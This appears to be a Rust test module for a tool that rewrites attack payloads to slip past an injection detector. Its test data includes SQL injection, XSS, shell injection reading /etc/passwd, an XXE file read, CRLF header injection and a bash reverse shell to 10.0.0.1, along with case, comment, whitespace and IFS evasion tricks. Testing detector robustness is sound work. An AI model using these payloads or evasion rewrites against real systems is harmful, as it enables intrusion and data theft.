    fn text(bytes: Vec<u8>) -> String {
        String::from_utf8(bytes).expect("the rewrites keep UTF-8")
    }

    #[test]
    fn names_round_trip_and_are_unique() {
        for &rewrite in Rewrite::ALL {
            assert_eq!(Rewrite::from_name(rewrite.name()), Some(rewrite));
            assert_eq!(rewrite.to_string(), rewrite.name());
        }
        let mut names: Vec<_> = Rewrite::ALL.iter().map(|rewrite| rewrite.name()).collect();
        names.sort_unstable();
        names.dedup();
        assert_eq!(names.len(), Rewrite::ALL.len());
        assert_eq!(Rewrite::from_name("nothing"), None);
    }

    #[test]
    fn the_kinds_of_rewrites_are_disjoint() {
        for category in Category::ALL {
            for rewrite in Rewrite::equivalences(category) {
                assert!(!Rewrite::dilutions(category).contains(rewrite));
                assert_ne!(*rewrite, Rewrite::Context);
            }
            assert!(!Rewrite::dilutions(category).contains(&Rewrite::Context));
        }
    }

    #[test]
    fn case_changes_touch_only_keywords_and_names() {
        let sql = b"1' UNION SELECT name FROM users--";
        for output in apply_all(Rewrite::SqlKeywordCase, sql) {
            assert!(output.eq_ignore_ascii_case(sql));
            let changed: Vec<usize> = (0..sql.len()).filter(|&at| output[at] != sql[at]).collect();
            assert_eq!(changed.len(), 1);
            assert!(
                !b"name users".contains(&sql[changed[0]]) || sql[changed[0]].is_ascii_uppercase()
            );
            assert_eq!(&output[16..20], b"name");
            assert_eq!(&output[26..31], b"users");
        }
        let markup = b"<img src='Pic.png' onerror=alert(1)>";
        for output in apply_all(Rewrite::MarkupCase, markup) {
            assert!(output.eq_ignore_ascii_case(markup));
            // Values keep their case.
            assert_eq!(&output[9..18], b"'Pic.png'");
            assert_eq!(&output[27..35], b"alert(1)");
        }
    }

    #[test]
    fn spacing_rewrites_keep_what_their_interpreters_read() {
        let sql = b"1' OR 1=1--";
        for output in apply_all(Rewrite::SqlComment, sql) {
            let collapsed: String = text(output)
                .replace("/**/", " ")
                .split_whitespace()
                .collect();
            assert_eq!(collapsed, "1'OR1=1--");
        }
        for output in apply_all(Rewrite::SqlWhitespace, sql) {
            assert_eq!(output.len(), sql.len());
            assert!(
                output
                    .iter()
                    .zip(sql)
                    .all(|(&a, &b)| a == b || (b == b' ' && b"\t\n\r\x0b\x0c".contains(&a)))
            );
        }
        for output in apply_all(Rewrite::SqlWhitespace, b"1%20OR%201=1") {
            let mut decoded = text(output);
            for escape in ["%20", "%09", "%0a", "%0d", "%0b", "%0c"] {
                decoded = decoded.replace(escape, " ");
            }
            assert_eq!(decoded, "1 OR 1=1");
        }
        let shell = b"; cat /etc/passwd";
        for output in apply_all(Rewrite::ShellQuote, shell) {
            let unquoted = text(output)
                .replace("''", "")
                .replace("\"\"", "")
                .replace('\\', "");
            assert_eq!(unquoted.as_bytes(), shell);
        }
        for output in apply_all(Rewrite::ShellQuote, b"a${IFS}b$IFS$9cat") {
            let output = text(output);
            assert!(
                output.contains("${IFS}") && output.contains("$IFS$9"),
                "{output}"
            );
        }
        for output in apply_all(Rewrite::ShellSeparator, shell) {
            let words: Vec<String> = text(output)
                .replace("${IFS}", " ")
                .replace("$IFS$9", " ")
                .split_whitespace()
                .map(str::to_owned)
                .collect();
            assert_eq!(words, [";", "cat", "/etc/passwd"]);
        }
        let path = b"../../etc/passwd";
        for output in apply_all(Rewrite::PathSegment, path) {
            let output = text(output);
            let normal: Vec<&str> = output
                .split('/')
                .filter(|part| !part.is_empty() && *part != ".")
                .collect();
            assert_eq!(normal, ["..", "..", "etc", "passwd"]);
        }
        let markup = b"x <img src=x onerror=alert(1)> y";
        let mut seen = 0;
        for output in apply_all(Rewrite::MarkupSeparator, markup) {
            assert_eq!(output.len(), markup.len());
            // Only the spaces inside the tag change.
            assert_eq!(&output[..2], b"x ");
            assert_eq!(&output[output.len() - 2..], b" y");
            seen += 1;
        }
        assert!(seen > 0);
        for template in [&b"{{7*7}}"[..], b"${7*7}", b"{%print 7%}"] {
            for output in apply_all(Rewrite::TemplateSpace, template) {
                let output = text(output);
                assert!(
                    !output.contains("} }") && !output.contains("{ {") && !output.contains("% }"),
                    "{output}"
                );
                let collapsed: Vec<u8> = output.bytes().filter(|&byte| byte != b' ').collect();
                let original: Vec<u8> = template
                    .iter()
                    .copied()
                    .filter(|&byte| byte != b' ')
                    .collect();
                assert_eq!(collapsed, original);
            }
        }
        for output in apply_all(Rewrite::LineEnd, b"x\r\nSet-Cookie: a=b") {
            assert_eq!(output, b"x\nSet-Cookie: a=b");
        }
        for output in apply_all(Rewrite::LineEnd, b"x%0D%0aSet-Cookie:%20a=b") {
            assert_eq!(output, b"x%0aSet-Cookie:%20a=b");
        }
    }

    #[test]
    fn dilutions_add_words_where_the_interpreter_ignores_them() {
        for output in apply_all(Rewrite::SqlCommentText, b"1 OR 1=1") {
            let output = text(output);
            assert!(!output.contains("bad */ word"), "{output}");
            let uncommented = output.replace("/*filler*/", " ").replace("/*<b>*/", " ");
            assert_eq!(uncommented, "1 OR 1=1");
        }
        for output in apply_all(Rewrite::SqlCommentText, b"admin'--") {
            assert!(output.starts_with(b"admin'-- "));
        }
        for output in apply_all(Rewrite::ShellCommentText, b"; id") {
            assert!(output.starts_with(b"; id #"));
        }
        for output in apply_all(Rewrite::Text, b"<svg onload=alert(1)>") {
            let output = text(output);
            // A word with markup is skipped.
            assert!(!output.contains("<b>"), "{output}");
            assert!(output.contains("<svg onload=alert(1)>"));
        }
        for output in apply_all(Rewrite::Context, b"id=1") {
            assert!(output == b"a=1&id=1" || output == b"id=1&a=1");
        }
    }

    #[test]
    fn rewrites_keep_the_name_of_the_parameter_and_values_and_xml() {
        for &rewrite in Rewrite::ALL {
            for output in apply_all(rewrite, b"name=x' AND 1=1--") {
                assert!(
                    output.starts_with(b"name=") || output.starts_with(b"a=1&name="),
                    "{rewrite}"
                );
            }
        }
        let markup = b"<a href=//x.example/'p' onclick=Go(1)>";
        for output in apply_all(Rewrite::MarkupCase, markup) {
            assert!(contains(&output, b"=//x.example/'p' "), "{}", text(output));
            assert!(contains(&output, b"=Go(1)"), "{}", text(output));
        }
        let xml = b"<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><foo>&xxe;</foo>";
        assert!(apply_all(Rewrite::MarkupCase, xml).is_empty());
        for output in apply_all(Rewrite::MarkupSeparator, xml) {
            assert!(contains(&output, b"\"file:///etc/passwd\""));
            // No `/` separates the names of XML.
            let slashes = |bytes: &[u8]| bytes.iter().filter(|&&byte| byte == b'/').count();
            assert_eq!(slashes(&output), slashes(xml));
        }
        for output in apply_all(
            Rewrite::ShellSeparator,
            b"bash -i >& /dev/tcp/10.0.0.1/8080 0>&1",
        ) {
            let output = text(output);
            assert!(
                output.contains(">& /dev/tcp/10.0.0.1/8080 0>&1"),
                "{output}"
            );
        }
    }

    #[test]
    fn rewrites_that_apply_nowhere_return_none() {
        let mut rng = Rng(3);
        for &rewrite in Rewrite::ALL {
            assert_eq!(rewrite.apply(b"", &mut rng, &[], &[]), None, "{rewrite}");
        }
    }

    #[test]
    fn a_search_never_raises_the_margin_and_is_deterministic() {
        let detector = Detector::new();
        let search = Search::new(&detector)
            .rewrites(Rewrite::ALL)
            .budget(300)
            .seed(7);
        for payload in [
            &b"1' UNION SELECT username, password FROM users--"[..],
            b"<script>alert(document.cookie)</script>",
            b"; cat /etc/passwd",
            b"{{7*7}}",
        ] {
            let outcome = search.run(payload);
            assert!(outcome.margin() <= outcome.initial_margin());
            assert!(outcome.evaluations() <= 300);
            assert!(outcome.input().len() <= payload.len() + 512);
            assert_eq!(outcome, search.run(payload));
            assert_eq!(outcome.detection(), detector.detect(outcome.input()));
            assert_eq!(
                outcome.margin(),
                search.margin(outcome.input(), outcome.categories())
            );
            assert_eq!(
                outcome.evaded(),
                outcome
                    .detection()
                    .flagged()
                    .intersection(outcome.categories())
                    .is_empty()
            );
        }
    }

    #[test]
    fn the_margin_orders_like_the_scores() {
        let detector = Detector::new();
        let search = Search::new(&detector);
        let sql = CategorySet::from(Category::SqlInjection);
        assert!(search.margin(b"1' UNION SELECT username, password FROM users--", sql) >= 0);
        assert!(search.margin(b"the quick brown fox", sql) < 0);
        assert_eq!(search.margin(b"x", sql), i64::MIN);
    }

    #[test]
    fn an_input_that_is_not_flagged_needs_no_search() {
        let detector = Detector::new();
        let outcome = Search::new(&detector).run(b"hello world");
        assert!(outcome.evaded());
        assert_eq!(outcome.evaluations(), 0);
        assert_eq!(outcome.input(), b"hello world");
        assert!(outcome.categories().is_empty());
    }

    #[test]
    fn a_search_ends_when_the_categories_are_no_longer_flagged() {
        // Thresholds of 255 flag only saturated scores, which a few
        // rewrites leave.
        let detector = Detector::from_parts(Scorer::new(), Thresholds::uniform(Threshold::at(255)));
        let outcome = Search::new(&detector)
            .categories(Category::SqlInjection)
            .rewrites(&[Rewrite::Context, Rewrite::SqlWhitespace])
            .run(b"1' OR '1'='1");
        assert_eq!(
            outcome.evaded(),
            outcome.scores().get(Category::SqlInjection) < 255
        );
    }

    #[test]
    fn debug_output_shows_no_input_bytes() {
        let detector = Detector::new();
        let outcome = Search::new(&detector)
            .budget(10)
            .run(b"<script>secret</script>");
        let text = format!("{outcome:?}");
        assert!(!text.contains("secret"));
        assert!(text.contains("len"));
    }
}
